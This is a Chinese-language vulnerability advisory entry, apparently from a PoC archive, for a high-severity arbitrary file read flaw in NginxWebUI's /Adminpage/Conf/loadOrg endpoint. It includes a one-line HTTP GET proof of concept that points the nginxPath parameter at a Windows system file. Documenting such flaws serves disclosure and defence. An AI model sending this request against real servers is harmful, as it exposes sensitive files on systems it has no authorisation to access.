---
title: NginxWebUI /Adminpage/Conf/loadOrg 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: NginxWebUI
published: '2026-07-24'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/1NKGcp0q6m1lDzTWnELmVryLKkos8H371IwPdmlYuPHeK63yUmtTMtugghXCVwnyMPko7SwgyTdjnaMmFYOZ4oylSqza5k0Solxt5CSoRac
references:
- https://gobysec.net/updates#
---

# NginxWebUI /Adminpage/Conf/loadOrg 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1NKGcp0q6m1lDzTWnELmVryLKkos8H371IwPdmlYuPHeK63yUmtTMtugghXCVwnyMPko7SwgyTdjnaMmFYOZ4oylSqza5k0Solxt5CSoRac) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：NginxWebUI
- **收录日期**：2026-07-24
- **PoC 状态**：Public

## 描述

NginxWebUI 是一款面向 Nginx 服务管理的 Web 可视化运维工具，提供站点配置、证书管理、反向代理、负载均衡、远程管理和在线发布等功能，常用于服务器 Nginx 配置集中化管理场景。NginxWebUI /Adminpage/Conf/loadOrg 接口存在文件读取漏洞，攻击者可通过该接口读取服务器敏感文件，造成敏感信息泄露。

## PoC

```http
GET /Adminpage/Conf/loadOrg?nginxPath=C://windows//win.ini HTTP/1.1
```

独立文件：[`pocs/2026/2026_nginxwebui-adminpage-conf-loadorg-文件读取漏洞.http`](../../pocs/2026/2026_nginxwebui-adminpage-conf-loadorg-文件读取漏洞.http)


## 参考链接

- https://gobysec.net/updates#
